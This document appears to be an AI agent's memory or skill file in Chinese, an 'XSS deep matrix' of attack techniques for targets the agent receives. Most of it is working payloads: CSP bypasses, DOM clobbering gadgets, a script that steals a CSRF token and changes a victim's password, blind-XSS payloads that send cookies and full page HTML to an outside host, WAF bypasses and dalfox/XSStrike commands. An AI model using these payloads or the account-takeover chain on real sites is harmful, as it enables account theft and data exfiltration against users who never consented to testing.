---
name: xss-deep-matrix-v1
description: XSS深度矩阵v1.0 — CSP绕过7法+CSS Nonce泄漏/mXSS CVE-2026-0540/DOM Clobbering 497零日HULK/Blind XSS/XSS→ATO/现代6框架
metadata:
  type: reference
  category: web-attack
  priority: P0
  node_type: memory
  originSessionId: a3d76ff6-f03a-44d7-841c-a6e7da8add5b
---

# XSS深度矩阵 v1.0

## CSP绕过全矩阵

| 技术 | 条件 | Payload |
|------|------|---------|
| Nonce泄漏(CSS) | style-src未限制 | CSS属性选择器逐字外带nonce: `input[value^="a"]{background:url(https://example.com/?char=a)}` |
| bfcache操纵 | 缓存+CSRF动态内容 | bfcache返回带已知nonce的旧HTML |
| 缺失base-uri | 无base-uri指令 | `<base href="https://example.com/">` |
| JSONP注入 | 白名单含JSONP端点 | `<script src="...?callback=alert(1)">` |
| 文件上传'self' | 上传js+script-src 'self' | `<script src="/uploads/evil.js">` |
| Script Gadgets | 存在可利用可信脚本 | 操纵可信脚本内部逻辑 |

### CSS Nonce泄漏三阶段攻击
```
阶段1: CSS属性选择器逐字符外带nonce
阶段2: CSRF在用户profile写入XSS payload + bfcache缓存
阶段3: 用户后退→bfcache返回旧HTML(已知nonce)+动态内容渲染payload
```

## mXSS突变XSS（2025-2026）

**CVE-2026-0540 — DOMPurify Re-Contextualization mXSS（3.1.3-3.3.1）：**
```
DOMPurify清洗 → 安全
  ↓ 拼入 <div><script> + 清洗结果 + </script></div>
  ↓ innerHTML二次解析 → 突变! </xmp>提前关闭特殊上下文
  ↓ <img onerror=...>脱离属性上下文执行
```
**防御：** 一次解析一次插入，避免序列化-重解析往返。RETURN_DOM_FRAGMENT=true。

## DOM Clobbering — 2025最大突破

**HULK工具（USENIX Security '25/DEF CON 33）**：符号执行自动化检测，497个零日gadget，19个CVE。
```html
<!-- CVE-2024-43788 — Webpack AutoPublicPathRuntimeModule -->
<img name="currentScript" src="https://example.com/">
<!-- CVE-2024-47885 — Astro <ViewTransitions /> -->
<iframe name="scripts">alert(1)</iframe>
<!-- CVE-2024-43805 — JupyterLab + MathJax v3.2.2 -->
<img name="currentScript" src="http://example.com">
```

## XSS→账户接管完整链
```javascript
// 1. 窃取CSRF Token
var csrfToken = document.cookie.match("csrftoken=([^;]+)")[1];
// 2. 带凭据请求
var xhr = new XMLHttpRequest();
xhr.open("POST", "/api/change-password", true);
xhr.withCredentials = true;
xhr.setRequestHeader("X-CSRFToken", csrfToken);
xhr.send(JSON.stringify({new_password: "hacked123!"}));
```

## Blind XSS部署
**注入点优先级：** 客服工单>财务流程>内容审核>HTTP头(User-Agent)>分析参数(UTM)>文件EXIF>错误日志
```html
<!-- import()方式（推荐） -->
<img src=x onerror="import('https://example.com/log')">
<!-- 全页面外带 -->
<script>fetch('https://example.com/exfil',{method:'POST',
  body:JSON.stringify({cookie:document.cookie,url:location.href,html:document.documentElement.innerHTML})});</script>
```

## 现代框架XSS攻击面
| 框架 | P0风险 | Payload |
|------|--------|---------|
| React | dangerouslySetInnerHTML | `<div dangerouslySetInnerHTML={{__html:'<img src=x onerror=alert(1)>'}} />` |
| Vue | v-html | `<div v-html="'<img src=x onerror=alert(1)>'"></div>` |
| Angular | bypassSecurityTrustHtml() | `sanitizer.bypassSecurityTrustHtml('<img src=x onerror=alert(1)>')` |
| React | href注入 | `<a href={userInput}>` → `javascript:alert(1)` |

## WAF绕过
```html
<!-- Object标签绕过 -->
<object data="https://example.com/exfil?cookie=">
<!-- OWASP CRS Multipart编码绕过 CVE-2026-21876(CVSS 9.3) -->
<!-- 早期segment放UTF-7编码payload，最后segment正常UTF-8 -->
```

## DalFox/XSStrike最佳参数
```bash
dalfox url http://target --sxss --sxss-url https://target/comments  # 存储型
dalfox url http://target -b https://your-callback-url  # Blind XSS
dalfox url http://target --waf-evasion --headless --dom-based  # WAF绕过
python xsstrike.py -u "http://target/page?param=test" --waf-bypass
```

## PostMessage XSS + Service Worker劫持
```javascript
// 脆弱代码: 缺少origin验证
window.addEventListener('message', function(event) {
  document.getElementById('output').innerHTML = event.data;
});
// 攻击: window.frames[0].postMessage('<img src=x onerror=alert(document.cookie)>', '*');
// SW劫持 via DOM Clobbering
<img name="currentScript" src="https://example.com/">
```

**Why:** XSS在2025-2026进入新时代——CSP bypass爆发、DOM Clobbering自动化发现497零日、mXSS重复绕过DOMPurify。单一XSS已不是终点，XSS→ATO完整链是标准攻击路径。
**How to apply:** 收到目标→T-0-2/P0-15全参数反射XSS检测→发现注入点→查此矩阵→选择CSP绕过/Blind XSS部署/XSS→ATO链

## 关联知识
- [[six-vuln-master-reference-v1]] — 六大漏洞总纲+跨漏洞组合链
- [[xss-csrf-ato-chain]] — XSS→CSRF→账户接管完整链
- [[vulnerability-chaining-master]] — 漏洞组合拳总纲
- [[waf-bypass-webshell-evasion-skill]] — WAF绕过+XSS WAF绕过
- [[spa-frontend-conquest-skill]] — SPA前端全攻克（现代框架XSS）
